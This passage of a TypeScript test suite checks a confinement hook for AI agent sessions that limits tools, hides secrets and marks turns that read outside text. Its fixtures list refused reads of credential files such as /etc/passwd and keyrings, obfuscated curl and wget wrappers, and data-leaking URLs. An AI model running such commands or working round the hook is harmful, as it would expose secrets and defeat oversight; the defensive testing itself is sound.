          type: "custom",
          prompt: "",
        },
        // No settings file: user settings carry hooks, plugins and env a lead must not inherit.
        settingSources: [],
        // Every built-in but the provider's own web search, which the hook asks the turn about.
        disallowedTools: [
          ...(lead.disallowedTools ?? []),
          ...builtinTools.filter((tool) => tool !== "WebSearch"),
        ],
        strictMcpConfig: true,
        // Avalon’s MCP endpoint provides its own fixed proxy toolbox.
        tools: ["WebSearch"],
        mcpServers: { "t3-code": { type: "http", url: "http://127.0.0.1/avalon" } },
        // Only the owner's model credentials come from their settings.
        settings: {
          apiKeyHelper: "gateway-token",
          ...(typeof lead.settings === "object" ? lead.settings : {}),
          // G07: auto-memory's folder, under the host's home, named the account to a teammate.
          autoMemoryEnabled: false,
          autoDreamEnabled: false,
          // The memory checkout's git status would move ahead of the cached instructions.
          includeGitInstructions: false,
          env: { ANTHROPIC_BASE_URL: "https://gateway.test", ENABLE_TOOL_SEARCH: "false" },
        },
        env: {
          PATH: "/usr/bin",
          HOME: "/home/avalon",
          ANTHROPIC_BASE_URL: "https://gateway.test",
          CLAUDE_CONFIG_DIR: configDir,
          ENABLE_TOOL_SEARCH: "false",
          CLAUDE_CODE_DISABLE_AUTO_MEMORY: "1",
          MCP_CONNECTION_NONBLOCKING: "0",
        },
      } satisfies typeof leadRest;
      const conversationalBaseline = {
        ...confinedBaseline,
        env: { ...confinedBaseline.env, CLAUDE_CODE_PROMPT_CACHE_TTL: "1h" },
      };
      assert.deepStrictEqual(leadRest, conversationalBaseline);
      const { hooks: sharedHooks, ...sharedRest } = sharedOpened ?? lead;
      assert.deepStrictEqual(sharedRest, conversationalBaseline);
      for (const [seat, expectedPrompt] of [
        [reviewOpened, REVIEW_SEAT_INSTRUCTIONS],
        [billsOpened, BILLS_SEAT_INSTRUCTIONS],
      ] as const) {
        const { hooks, ...rest } = seat ?? lead;
        assert.deepStrictEqual(rest, {
          ...confinedBaseline,
          systemPrompt: { type: "custom", prompt: expectedPrompt },
          tools: [],
          disallowedTools: [...(lead.disallowedTools ?? []), ...builtinTools],
        });
        assert.deepStrictEqual(Object.keys(hooks ?? {}), ["PreToolUse"]);
      }
      assert.sameMembers(Object.keys(sharedHooks ?? {}), [
        "PreToolUse",
        "SessionStart",
        "UserPromptSubmit",
        "PreCompact",
        "PostCompact",
      ]);
      assert.notProperty(dreamOpened?.env ?? {}, "CLAUDE_CODE_PROMPT_CACHE_TTL");
      assert.notProperty(
        typeof dreamOpened?.settings === "object" ? dreamOpened.settings : {},
        "idleCompaction",
      );
      assert.deepStrictEqual(leadHooks?.PreToolUse?.length, 1);
      for (const name of avalonSecretVariables) {
        assert.notProperty(leadOpened?.env ?? {}, name);
        assert.notProperty(dreamOpened?.env ?? {}, name);
        assert.notProperty(sharedOpened?.env ?? {}, name);
      }
      // The confinement hook is what the session runs: Avalon's tools, and nothing else.
      const leadAllows = (tool: string, input: unknown) => hookAllows(leadOpened, tool, input);
      assert.isTrue(yield* Effect.promise(() => leadAllows("ToolSearch", { query: "chart" })));
      for (const [tool, input] of [
        ["Read", { file_path: "notes.md" }],
        ["Glob", { pattern: "**/*.md" }],
        ["Read", { file_path: "/etc/passwd" }],
        ["Read", { file_path: "/proc/self/environ" }],
        ["Read", { file_path: "~/.local/share/keyrings/login.keyring" }],
        ["Read", { file_path: `${config.baseDir}/service.env` }],
        ["Read", { file_path: "../memory-read-b/notes.md" }],
        ["Grep", { pattern: "token", path: "/home" }],
        ["Glob", { pattern: "/**" }],
      ] as const)
        assert.isFalse(yield* Effect.promise(() => leadAllows(tool, input)), JSON.stringify(input));
      assert.isFalse(
        yield* Effect.promise(() => hookAllows(sharedOpened, "Read", { file_path: "notes.md" })),
      );
      for (const slug of ["room", "other-chat"])
        for (const tool of ["Read", "Edit", "Write"])
          assert.isFalse(
            yield* Effect.promise(() =>
              hookAllows(sharedOpened, tool, {
                file_path: `${config.baseDir}/claude/projects/${slug}/d2426fa0-57f0-4119-a2ae-1d75299b322f.jsonl`,
              }),
            ),
          );
      assert.isFalse(
        yield* Effect.promise(() => hookAllows(sharedOpened, "Bash", { command: "pwd" })),
      );
      assert.isTrue(
        yield* Effect.promise(() =>
          hookAllows(sharedOpened, "mcp__t3-code__avalon_chat_post", { text: "hi" }),
        ),
      );
      assert.isUndefined(otherOpened?.strictMcpConfig);
      assert.deepStrictEqual(dreamOpened?.systemPrompt, dream.systemPrompt);
      const dreamSettings = dreamOpened?.settings;
      assert.notProperty(
        (typeof dreamSettings === "object" ? dreamSettings.env : undefined) ?? {},
        "ENABLE_TOOL_SEARCH",
      );
      // A dream keeps the edit tools its checkout needs.
      assert.deepStrictEqual(dreamOpened?.tools, DreamIsolation.dreamTools);
      assertNoDietSettings(dreamOpened);
      assert.isFalse((dreamOpened?.disallowedTools ?? []).includes("Edit"));
      assert.isDefined(leadOpened?.mcpServers?.["t3-code"]);
      // A turn someone besides the owner reads can't open the memory checkout it runs in.
      assert.deepStrictEqual(sharedOpened?.tools, ["WebSearch"]);
      assert.isTrue(
        yield* Effect.promise(() => hookAllows(sharedOpened, "ToolSearch", { query: "chart" })),
      );
      for (const tool of builtinTools.filter((name) => name !== "WebSearch"))
        assert.include(sharedOpened?.disallowedTools ?? [], tool);
      // No Avalon turn behind the session to mark: its web search is refused too.
      assert.strictEqual(
        yield* Effect.promise(() => hookDenial(sharedOpened, "WebSearch", { query: "tiles" })),
        SESSION_REFUSAL.none,
      );
      assert.isDefined(sharedOpened?.mcpServers?.["t3-code"]);
      // An outsider's pull request's review: its own short system prompt, and no web search.
      assert.deepStrictEqual(reviewOpened?.systemPrompt, {
        type: "custom",
        prompt: REVIEW_SEAT_INSTRUCTIONS,
      });
      assert.deepStrictEqual(reviewOpened?.tools, []);
      for (const tool of builtinTools) assert.include(reviewOpened?.disallowedTools ?? [], tool);
      assert.strictEqual(
        yield* Effect.promise(() => hookDenial(reviewOpened, "WebSearch", { query: "tiles" })),
        "This review has no web search.",
      );
      // Bills from outside: the bills seat's own short instructions, and no built-in.
      assert.deepStrictEqual(billsOpened?.systemPrompt, {
        type: "custom",
        prompt: BILLS_SEAT_INSTRUCTIONS,
      });
      assert.deepStrictEqual(billsOpened?.tools, []);
      for (const tool of builtinTools) assert.include(billsOpened?.disallowedTools ?? [], tool);
      assert.strictEqual(
        yield* Effect.promise(() => hookDenial(billsOpened, "WebSearch", { query: "tiles" })),
        BILLS_REFUSAL,
      );
    }).pipe(
      Effect.scoped,
      Effect.provide(
        ServerConfig.layerTest(process.cwd(), { prefix: "avalon-lead-isolation-" }).pipe(
          Layer.provideMerge(NodeServices.layer),
        ),
      ),
    ),
);

it.effect(
  "the owner's own turns get Claude Code's tools while the turn admits them, GitHub or not",
  () =>
    Effect.gen(function* () {
      const { stateDir } = yield* ServerConfig.ServerConfig;
      const fs = yield* FileSystem.FileSystem;
      const memory = `${stateDir}/kin/demo-a/memory-read`;
      yield* fs.makeDirectory(memory, { recursive: true });
      yield* fs.writeFileString(`${memory}/notes.md`, "x");
      const sql = yield* SqlClient.SqlClient;
      const orgId = AvalonOrgId.make("org-full");
      const agentId = AvalonAgentId.make("tech");
      yield* ownerOnlyWakeup({ orgId, agentId, wakeupId: "wake-full" });
      // The policy Avalon builds (`AgentSession.sessionPolicyLayer`), with its tool folders stood in.
      const services = Context.make(
        AvalonAgentSessionPolicy,
        AvalonAgentSessionPolicy.of({
          recordRefusal: (...args) =>
            recordRefusal(...args).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
          refusal: (threadId) =>
            fullSessionRefusal(threadId).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
          webSearch: (threadId, host) =>
            webSearchRefusal(threadId, host).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
          work: (threadId) =>
            companyWork(threadId).pipe(
              Effect.map(({ work }) => work),
              Effect.provideService(SqlClient.SqlClient, sql),
            ),
          toolDirectories: ["/avalon-home/avalon-tools/gh-pinned"],
          agentName: (threadId) =>
            Effect.succeed(threadId === `${STORED_ID.prefix}tech` ? "Tech lead" : undefined),
        }),
      ).pipe(Context.add(SqlClient.SqlClient, sql)) as Context.Context<AvalonServices>;
      const opened: Array<ClaudeAdapter.ClaudeAgentSdkQueryOptions> = [];
      const base = Layer.succeed(
        ClaudeAdapter.ClaudeAgentSdkQueryRunner,
        ClaudeAdapter.ClaudeAgentSdkQueryRunner.of({
          allocateSessionId: Effect.succeed("session"),
          open: (input) =>
            Effect.sync(() => opened.push(input.options)).pipe(
              Effect.andThen(Effect.die("unused session")),
            ),
          forkSession: () => Effect.die("unused fork"),
          subagentLaunchToolUseId: () => Effect.die("unused lookup"),
          subagentModel: () => Effect.succeed(null),
          assertComplete: Effect.void,
        }),
      );
      const lead = optionsAt(memory, { PATH: "/usr/bin", HOME: "/home/avalon" });
      const open = (
        threadId: string,
        options: ClaudeAdapter.ClaudeAgentSdkQueryOpenInput["options"] = lead,
      ) =>
        Effect.gen(function* () {
          const runner = yield* ClaudeAdapter.ClaudeAgentSdkQueryRunner;
          yield* runner
            .open({
              threadId: ThreadId.make(threadId),
              providerSessionId: ProviderSessionId.make("session"),
              options,
            })
            .pipe(Effect.exit);
          return opened.at(-1);
        }).pipe(
          Effect.provide(
            claude.install(base).pipe(
              Layer.provide(Layer.succeed(HostProcess.HomeDirectory, stateDir)),
              Layer.provide(
                Layer.succeed(AvalonServer, {
                  taskCardUpdater: Layer.empty,
                  services: Option.some(services),
                  subscribeForViewer: Option.none(),
                }),
              ),
              Layer.provide(
                ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: true })),
              ),
            ),
          ),
        );
      const full = yield* open(`${STORED_ID.prefix}tech`);
      assert.deepStrictEqual(
        [...OWNER_SEAT_NO_SUBAGENTS],
        [
          "Agent",
          "Task",
          "Workflow",
          "ListAgents",
          "ReportFindings",
          "SendMessage",
          "TaskStop",
          "DesignSync",
          "Skill",
        ],
      );
      assert.includeMembers(contextBudget.avalonLeadOwnerNativeTools, [...OWNER_SEAT_NATIVE_TOOLS]);
      assert.isDefined(full);
      if (full === undefined) return;
      assert.notProperty(full, "maxTurns");
      const { hooks: fullHooks, env: fullEnv, settings: fullSettings, ...fullRequest } = full;
      const { env: _env, settings: leadSettings, ...leadRequest } = lead;
      assert.deepStrictEqual(
        yield* Effect.forEach(
          [
            [`${STORED_ID.prefix}tech`, undefined],
            [`${STORED_ID.prefix}tech`, "5m"],
            [`${STORED_ID.shared}tech`, undefined],
            [`${STORED_ID.shared}tech`, "5m"],
            [`${STORED_ID.shared}bills:tech`, undefined],
            [`${STORED_ID.shared}review:tech`, undefined],
            [`${STORED_ID.shared}triage:tech`, undefined],
          ] as const,
          ([thread, override]) =>
            open(thread, {
              ...lead,
              env: { ...lead.env, CLAUDE_CODE_PROMPT_CACHE_TTL: override },
            }).pipe(Effect.map((options) => options?.env?.CLAUDE_CODE_PROMPT_CACHE_TTL)),
        ),
        ["1h", "5m", "1h", "5m", undefined, undefined, undefined],
      );
      assert.deepStrictEqual(fullRequest, {
        ...leadRequest,
        systemPrompt: {
          type: "custom",
          prompt: "",
        },
        settingSources: [],
        tools: [...OWNER_SEAT_NATIVE_TOOLS],
        disallowedTools: [
          ...new Set([
            ...(lead.disallowedTools ?? []),
            ...OWNER_SEAT_OFF,
            ...OWNER_SEAT_NO_SUBAGENTS,
          ]),
        ],
        strictMcpConfig: true,
      });
      assert.deepStrictEqual(fullEnv, {
        PATH: `${stateDir}/kin/gh-sign:/avalon-home/avalon-tools/gh-pinned:/usr/bin`,
        HOME: "/home/avalon",
        AVALON_AGENT_NAME: "Tech lead",
        ENABLE_TOOL_SEARCH: "false",
        CLAUDE_CODE_DISABLE_AUTO_MEMORY: "1",
        MCP_CONNECTION_NONBLOCKING: "0",
        CLAUDE_CODE_PROMPT_CACHE_TTL: "1h",
      });
      assert.deepStrictEqual(fullSettings, {
        ...(typeof leadSettings === "object" ? leadSettings : {}),
        attribution: { commit: "", pr: "", sessionUrl: false },
        includeCoAuthoredBy: false,
        autoMemoryEnabled: false,
        autoDreamEnabled: false,
        includeGitInstructions: false,
        env: { ENABLE_TOOL_SEARCH: "false" },
        idleCompaction: false,
        ...dietSettings,
      });
      assert.sameMembers(Object.keys(fullHooks ?? {}), [
        "PreToolUse",
        "PostToolUse",
        "SessionStart",
        "UserPromptSubmit",
        "PreCompact",
        "PostCompact",
      ]);
      for (const hook of [
        { ...hookBase, hook_event_name: "SessionStart", source: "startup" },
        { ...hookBase, hook_event_name: "SessionStart", source: "resume" },
        { ...hookBase, hook_event_name: "SessionStart", source: "compact" },
        { ...hookBase, hook_event_name: "UserPromptSubmit", prompt: "original wake-up" },
        {
          ...hookBase,
          hook_event_name: "PreCompact",
          trigger: "manual",
          custom_instructions: null,
        },
        {
          ...hookBase,
          hook_event_name: "PostCompact",
          trigger: "manual",
          compact_summary: "fixture",
        },
      ] satisfies ReadonlyArray<HookInput>) {
        const output = yield* hookOutputs(full, hook);
        if (hook.hook_event_name === "SessionStart") {
          const context = sessionStartContext(output).join("\n");
          assert.strictEqual(
            context,
            hook.source === "compact" ? avalonInstructions("owner", "claudeAgent").text : "",
          );
        } else assert.deepStrictEqual(output, [{}]);
      }
      const { mcpServers: _mcpServers, ...withoutMcp } = lead;
      const withoutSearch = yield* open(`${STORED_ID.prefix}tech`, withoutMcp);
      assert.deepStrictEqual(withoutSearch?.tools, [...OWNER_SEAT_NATIVE_TOOLS]);
      assert.strictEqual(withoutSearch?.env?.ENABLE_TOOL_SEARCH, "false");
      assert.notProperty(full, "skills");
      // The signing gh first, then the pinned one; Claude Code's own PR footer and trailer off.
      const signing = `${stateDir}/kin/gh-sign`;
      assert.strictEqual(
        full?.env?.PATH,
        `${signing}:/avalon-home/avalon-tools/gh-pinned:/usr/bin`,
      );
      assert.strictEqual(full?.env?.AVALON_AGENT_NAME, "Tech lead");
      assert.strictEqual(full?.env?.ENABLE_TOOL_SEARCH, "false");
      assert.include(
        yield* fs.readFileString(`${signing}/gh-policy.mjs`),
        'const REAL = "/avalon-home/avalon-tools/gh-pinned/gh";',
      );
      // git and the owner switch beside it, reading the App's files from Avalon's own folder.
      for (const name of ["git", "git-credential-avalon", "avalon-as-owner"])
        assert.include(
          yield* fs.readFileString(`${signing}/${name}`),
          `APP='${stateDir}/kin/gh-app'`,
        );
      const footerOff = (options: typeof full) =>
        typeof options?.settings === "object" &&
        options.settings.includeCoAuthoredBy === false &&
        JSON.stringify(options.settings.attribution) ===
          JSON.stringify({ commit: "", pr: "", sessionUrl: false });
      assert.isTrue(footerOff(full));
      // Any other T3 thread is left exactly as it was.
      const work = optionsAt("/work/acme/app", { PATH: "/usr/bin" });
      assert.strictEqual(yield* open("someone-elses-thread", work), work);
      assert.deepStrictEqual(full?.settingSources, []);
      assert.deepStrictEqual(full?.systemPrompt, {
        type: "custom",
        prompt: "",
      });
      const allows = (tool: string, input: unknown) =>
        Effect.promise(() => hookAllows(full, tool, input));
      const shell = { command: "gh auth status" };
      // No running turn on the thread, such as a run Avalon hasn't adopted: Avalon's tools only.
      assert.isFalse(yield* allows("Bash", shell));
      assert.isFalse(yield* allows("Read", { file_path: "notes.md" }));
      assert.isTrue(yield* allows("mcp__t3-code__memory_read", { id: "M-1" }));
      // A run T3 started by itself (a finished task's notice) while the owner's turn still runs:
      // no turn backs it, so every built-in tool is refused as with no turn at all.
      yield* sql`UPDATE avalon_wakeups SET status = 'running', thread_id = ${`${STORED_ID.prefix}tech`},
        audience = 'owner_only' WHERE wakeup_id = 'wake-full'`;
      yield* sql`INSERT INTO orchestration_v2_projection_runs (run_id, thread_id, ordinal, provider,
          status, requested_at, payload_json)
        VALUES ('run-notice', ${`${STORED_ID.prefix}tech`}, 9, 'claudeAgent', 'running', '',
          json_object('userMessageId', 'notice-full'))`;
      yield* sql`INSERT INTO orchestration_v2_projection_messages (message_id, thread_id, run_id,
          role, streaming, created_at, updated_at, payload_json)
        VALUES ('notice-full', ${`${STORED_ID.prefix}tech`}, 'run-notice', 'user', 0, '', '',
          json_object('createdBy', 'agent', 'creationSource', 'server'))`;
      for (const [tool, input] of [
        ["Bash", shell],
        ["Read", { file_path: "notes.md" }],
        ["Write", { file_path: "notes.md", content: "x" }],
        ["Edit", { file_path: "notes.md", old_string: "a", new_string: "b" }],
        ["Agent", { prompt: "look" }],
      ] as const)
        assert.isFalse(yield* allows(tool, input), tool);
      for (const [tool, input] of [
        ["WebSearch", { query: "invented vendor" }],
        ["WebFetch", { url: "https://vendor.example/docs" }],
      ] as const)
        assert.strictEqual(
          yield* Effect.promise(() => hookDenial(full, tool, input)),
          SESSION_REFUSAL.none,
          tool,
        );
      assert.isTrue(yield* allows("mcp__t3-code__memory_read", { id: "M-1" }));
      yield* sql`UPDATE orchestration_v2_projection_runs SET status = 'completed'
        WHERE run_id = 'run-notice'`;
      yield* sql`UPDATE avalon_wakeups SET status = 'running', thread_id = ${`${STORED_ID.prefix}tech`},
        audience = 'owner_only', run_id = 'run-full' WHERE wakeup_id = 'wake-full'`;
      yield* wakeupRun({
        threadId: `${STORED_ID.prefix}tech`,
        runId: "run-full",
        ordinal: 1,
        wakeupId: "wake-full",
        status: "running",
      });
      assert.isTrue(yield* allows("Bash", shell));
      assert.isTrue(yield* allows("Edit", { file_path: "/work/x/README.md" }));
      const hits = sql<
        { at: number } & Record<string, unknown>
      >`SELECT * FROM avalon_gate_hits WHERE org_id = ${orgId} ORDER BY rowid`;
      assert.isEmpty(yield* hits);
      // Its own page fetch or web search is outside text: the turn is marked before it runs, by
      // the page's host, and reads on as any outside-read turn does.
      const read = Effect.gen(function* () {
        const [row] = yield* sql<{ source: string }>`SELECT source FROM avalon_wakeup_outside_reads
          WHERE wakeup_id = 'wake-full'`;
        yield* sql`DELETE FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'wake-full'`;
        return row === undefined ? undefined : stampReads(row.source);
      });
      for (const [command, host] of [
        ["curl -s https://example.com/pricing?x=1", "example.com"],
        ["curl example.com/a", "example.com"],
        ["curl --url=https://example.com/a", "example.com"],
        ["curl localhost:3000/health https://example.com/a", "example.com"],
        ["pwd && /usr/bin/wget 'https://example.com/a' -O /tmp/fixture", "example.com"],
        ["git clone https://example.com/group/repo.git", "example.com"],
        ["git pull https://example.com/group/repo.git", "example.com"],
        ["git ls-remote git@example.com:group/repo.git", "example.com"],
        ["for u in a; do curl https://example.com/$u; done", "example.com"],
        ["if true; then curl https://example.com/a; else pwd; fi", "example.com"],
        ["if false; then pwd; elif curl https://example.com/a; then pwd; fi", "example.com"],
        ["while curl https://example.com/a; do pwd; done", "example.com"],
        ["{ curl https://example.com/a; }", "example.com"],
        ["(curl https://example.com/a)", "example.com"],
        ["! curl https://example.com/a", "example.com"],
        ["timeout --signal TERM -k2 10 curl https://example.com/a", "example.com"],
        ["sudo -u tester curl https://example.com/a", "example.com"],
        ["sudo -Eu tester curl https://example.com/a", "example.com"],
        ["sudo -Eubob curl https://example.com/a", "example.com"],
        ['eval "curl https://example.com/a"', "example.com"],
        ["eval curl https://example.com/a", "example.com"],
        ["env -S'curl https://example.com/a'", "example.com"],
        ["env --split-string='curl https://example.com/a'", "example.com"],
        ["sh -c -- 'curl https://example.com/a'", "example.com"],
        ["env -i -u HOME curl https://example.com/a", "example.com"],
        ["nice -n 5 curl https://example.com/a", "example.com"],
        ["nohup -- curl https://example.com/a", "example.com"],
        ["time -p curl https://example.com/a", "example.com"],
        ["stdbuf -oL curl https://example.com/a", "example.com"],
        ["command -- curl https://example.com/a", "example.com"],
        ["exec -a alias curl https://example.com/a", "example.com"],
        ["busybox wget https://example.com/a", "example.com"],
        ["printf '%s' a | xargs -I{} curl https://example.com/{}", "example.com"],
        ["echo `curl https://example.com/a`", "example.com"],
        ["out=$(curl https://example.com/a)", "example.com"],
        ['echo "$(curl https://example.com/a)"', "example.com"],
        ['echo "`curl https://example.com/a`"', "example.com"],
        [`sh -c 'bash -c "curl https://example.com/a"'`, "example.com"],

        ["git -C /work/repo fetch --depth 1 git@example.com:group/repo.git", "example.com"],
        ["git fetch --multiple ./repo git@example.invalid:repo.git", "example.invalid"],
        ["git clone https://example.invalid/repo clone:fixture", "example.invalid"],
        ...[
          "api repos/fixture/site/issues/1/comments",
          "api -X PATCH repos/fixture/site/issues/1 -f state=closed",
          "api -X GET search/issues -f q=fixture",
          "api graphql -f 'query={viewer{login}}'",
          "api graphql -f 'query=mutation { fixture }'",
          "api -XDELETE repos/fixture/site/issues/1",
          "api repos/fixture/site/issues -f title=fixture",
          "issue view 12 --comments",
          "issue list",
          "issue status",
          "issue artifact list 12",
          "issue artifact view 12 fixture",
          "issue develop 12 --list",
          "issue develop 12 --checkout",
          "issue develop 12 --list=false --checkout=true",
          "issue develop 12 --checkout=false -c",
          "issue develop 12 --checkout --base --checkout=false",
          "issue develop 12 --list=false --checkout=false -cbfixture",
          "issue develop 12 --list=false --checkout=true --worktree /tmp/fixture",
          "pr -R fixture/site view 3 --comments",
          "pr diff 3",
          "pr ls",
          "pr checks 3",
          "pr status",
          "pr checkout 3",
          "pr merge 1",
          "pr close 3",
          "pr reopen 3",
          "pr ready 3",
          "pr lock 3",
          "issue close 1",
          "issue reopen 1",
          "issue lock 1",
          "issue pin 1",
          "issue delete 1",
          "repo create new --template fixture/site --clone",
          "repo create new -p fixture/site -c",
          "codespace ssh -c fixture",
          "cs cp fixture.txt remote:fixture.txt",
          "alias set iv 'issue view'; gh iv 1",
          "fixture-extension 1",
          "ext exec fixture-extension --help",
          "co 3",
          "repo clone fixture/site",
          "repo fork fixture/site --clone",
          "repo view",
          "repo list fixture",
          "repo read-file README.md",
          "repo read-dir",
          "search code fixture",
          "gist view",
          "gist clone fixture",
          "gist list",
          "release view",
          "release list",
          "release download",
          "run view --log",
          "run download",
          "run watch 123",
          "workflow view --yaml",
          "discussion view 2",
          "project item-list 2",
          "agent view 2",
          "status",
        ].map((command) => [`gh ${command}`, "github.com"] as const),
        ["GH_HOST=forge.example gh repo view", "forge.example"],
        ["gh api --hostname forge.example user", "forge.example"],
        ["gh -R forge.example/fixture/site issue view 12", "forge.example"],
        ["gh repo clone forge.example/fixture/site", "forge.example"],
      ] as const) {
        expect.soft(yield* allows("Bash", { command }), command).toBe(true);
        expect.soft(yield* allows("Bash", { command: "cat /tmp/fixture" }), command).toBe(false);
        expect.soft(yield* read, command).toEqual([{ k: "web", host }]);
      }
      for (const command of [
        "git fetch origin",
        "git pull origin",
        "git submodule update",
        "git submodule update -- --remote",
        "git clone ../repo",
        "git fetch ./repo main:local-main",
        "git clone ./repo clone:fixture",
        "npm fetch",
        "echo curl",
        "gh auth status",
        "gh config list",
        "gh issue comment 1 --body fixture",
        "gh issue develop 12",
        "gh issue develop 12 --list=false --checkout=false",
        "gh issue develop 12 --list --list=false --checkout=false",
        "gh issue develop 12 -l -l=false",
        "gh repo fork fixture/site --clone=false",
        "gh search",
        "gh alias list",
        "gh repo create new --template fixture/site --clone=false",
        "gh api --silent -X PATCH repos/fixture/site/issues/1 -f state=closed",
        "gh api --silent -XDELETE repos/fixture/site/issues/1",
        "gh issue view --help",
      ]) {
        expect.soft(yield* allows("Bash", { command }), command).toBe(true);
        expect.soft(yield* read, command).toBeUndefined();
      }
      for (const [command, outside] of [
        ["curl localhost:3000/health", false],
        ["export http_proxy=http://proxy.example; curl http://localhost/a", true],
        ["export http_proxy=http://proxy.example; sh -c 'curl http://localhost/a'", true],
        ["curl -s http://localhost/a > /dev/null", false],
        ["curl localhost:3000 2>&1", false],
        ["curl --retry 5 http://localhost/a", false],
        ["curl --compressed http://localhost/a", false],
        ["curl --noproxy '*' http://localhost:3000/health", false],
        ["curl --noproxy * http://localhost:3000/health", true],
        ["curl --noproxy '*' https://example.invalid/health", true],
        [
          "curl --noproxy '*' --connect-to localhost:80:example.invalid:80 http://localhost/a",
          true,
        ],
        ["curl --json '{}' http://localhost/a", false],
        ["curl -T fixture.txt http://localhost/a", false],
        ["curl -s http://localhost/a > /dev/null && curl https://example.com/a", true],
        ["git submodule update --remote", true],
        ["curl -fsS http://127.4.3.2:8080/", false],
        ["curl --url=http://[::1]:3000/a http://0.0.0.0/a https://fixture.localhost/a", false],
        ["curl -H 'Accept: text/plain' -o /tmp/test http://localhost/a", false],
        ["curl --version", false],
        ["command -v curl", false],
        ['printf "%s" "curl https://example.com/a"', false],
        ["printf '%s' '$(curl https://example.com/a)'", false],
        ['echo "$(pwd) curl https://example.com/a"', false],
        ["timeout 10 curl localhost:3000/a", false],
        ["echo https://example.com/a | xargs -n1 curl", true],
        ["xargs -tI {} curl {} < urls", true],
        ['eval "curl localhost:3000/a"', false],
        ["curl --help all", false],
        ["curl -o /tmp/test -H 'Accept: text/plain'", false],
        ["wget --version", false],
        ["wget --max-redirect=0 -q http://localhost/a", false],
        ["curl -sSL localhost:3000/health", true],
        ["curl --resolve localhost:80:192.0.2.4 http://localhost/a", true],
        ["curl --connect-to localhost:80:example.com:80 http://localhost/a", true],
        ["curl -x https://proxy.example http://localhost/a", true],
        ["curl --proxy=https://proxy.example http://localhost/a", true],
        ["curl -K /tmp/curl.fixture", true],
        ["wget -i /tmp/urls.fixture", true],
        ["wget http://localhost/a", true],
      ] as const) {
        expect.soft(yield* allows("Bash", { command }), command).toBe(true);
        expect.soft(yield* allows("Bash", { command: "cat /tmp/fixture" }), command).toBe(!outside);
        const mark = yield* read;
        expect.soft(mark !== undefined, command).toBe(outside);
      }
      yield* sql`DELETE FROM avalon_gate_hits`;
      assert.isTrue(yield* allows("WebFetch", { url: "https://example.com/pricing?x=1" }));
      assert.isEmpty(yield* hits);
      const command = "printf invented-shell-argument";
      assert.isFalse(yield* allows("Bash", { command }));
      const rows = yield* hits;
      assert.isNumber(rows[0]?.at);
      assert.deepStrictEqual(
        rows.map(({ at: _at, ...row }) => row),
        [
          {
            rule: "session.outside",
            attempted: "Bash",
            place: "owner",
            org_id: orgId,
            agent_id: agentId,
            person_id: null,
            wakeup_id: "wake-full",
            chat_id: `${orgId}:owner-chat`,
            detail: null,
            release_at: null,
          },
        ],
      );
      assert.notInclude(JSON.stringify(yield* sql`SELECT * FROM avalon_gate_hits`), command);
      yield* sql`CREATE TRIGGER test_fail_block BEFORE INSERT ON avalon_gate_hits BEGIN SELECT RAISE(ABORT, 'fixture'); END`;
      assert.isFalse(yield* allows("Bash", { command }));
      assert.deepStrictEqual(yield* hits, rows);
      yield* sql`DROP TRIGGER test_fail_block`;
      assert.deepStrictEqual(yield* read, [{ k: "web", host: "example.com" }]);
      assert.isTrue(yield* allows("WebSearch", { query: "invented vendor" }));
      assert.isTrue(yield* allows("WebSearch", { query: "invented vendor pricing" }));
      // PostToolUse records links from search results (never from the model's query).
      yield* hookOutputs(full!, {
        ...hookBase,
        hook_event_name: "PostToolUse",
        tool_name: "WebSearch",
        tool_input: { query: "invented vendor https://query-only.example/leak" },
        tool_response: {
          query: "invented vendor https://query-only.example/leak",
          results: [
            {
              tool_use_id: "srvtoolu_1",
              content: [
                {
                  title: "Vendor docs",
                  url: "https://vendor.example/docs",
                  snippet:
                    "See https://vendor.example/pricing and https://vendor.example/slash/ for rates.",
                },
              ],
            },
            "Summary mentioning https://vendor.example/summary",
          ],
          durationSeconds: 1.2,
        },
        tool_use_id: "tool-search-1",
      });
      // Shown links (with or without #frag) are allowed; #frag is stripped in updatedInput.
      assert.isUndefined(
        yield* Effect.promise(() =>
          hookDenial(full, "WebFetch", { url: "https://vendor.example/docs" }),
        ),
      );
      // Shown links rewrite trailing slashes, casing, ports, dot segments, and #frag to the
      // recorded canonical address via updatedInput (both with and without a trailing slash).
      for (const [requested, canonical] of [
        ["https://vendor.example/docs#secret-frag", "https://vendor.example/docs"],
        ["https://vendor.example/docs/", "https://vendor.example/docs"],
        ["HTTPS://VENDOR.EXAMPLE:443/x/../docs/#bit1", "https://vendor.example/docs"],
        ["https://vendor.example/slash", "https://vendor.example/slash/"],
      ] as const) {
        const out = yield* hookOutputs(full!, {
          ...hookBase,
          hook_event_name: "PreToolUse",
          tool_name: "WebFetch",
          tool_input: { url: requested, prompt: "read" },
          tool_use_id: `tool-fetch-${requested}`,
        });
        assert.deepStrictEqual(
          out,
          [
            {
              hookSpecificOutput: {
                hookEventName: "PreToolUse",
                updatedInput: { url: canonical, prompt: "read" },
              },
            },
          ],
          requested,
        );
      }
      // Unseen links, query/path extensions, query-only and commentary-only links are refused with PAGE_NOT_GIVEN.
      for (const badUrl of [
        "https://example.com/compare",
        "https://vendor.example/docs?d=private-data",
        "https://vendor.example/docs/private-data",
        "https://query-only.example/leak",
        // Appears only in the search model's commentary, which can repeat the agent's own query.
        "https://vendor.example/summary",
      ]) {
        assert.strictEqual(
          yield* Effect.promise(() => hookDenial(full, "WebFetch", { url: badUrl })),
          PAGE_NOT_GIVEN,
          badUrl,
        );
      }
      // After a search, shell, file tools, native Agent, and external T3 tools stay refused while
      // marked helper delegation (`delegate_task`) is allowed.
      assert.isFalse(yield* allows("Bash", shell));
      assert.isFalse(yield* allows("Read", { file_path: "notes.md" }));
      assert.isFalse(yield* allows("Write", { file_path: "notes.md", content: "x" }));
      assert.isFalse(
        yield* allows("Edit", { file_path: "notes.md", old_string: "a", new_string: "b" }),
      );
      assert.isFalse(yield* allows("Agent", { prompt: "look" }));
      assert.isTrue(
        yield* outsideToolAllowed({ orgId, agentId, wakeupId: "wake-full" }, "delegate_task", {}),
      );
      assert.isFalse(
        yield* outsideToolAllowed(
          { orgId, agentId, wakeupId: "wake-full" },
          "t3_project_clone",
          {},
        ),
      );
      assert.deepStrictEqual(yield* read, [{ k: "web" }, { k: "web", host: "vendor.example" }]);
      // A turn woken by a pasted email starts marked as after reading a mail, so Claude Code's own
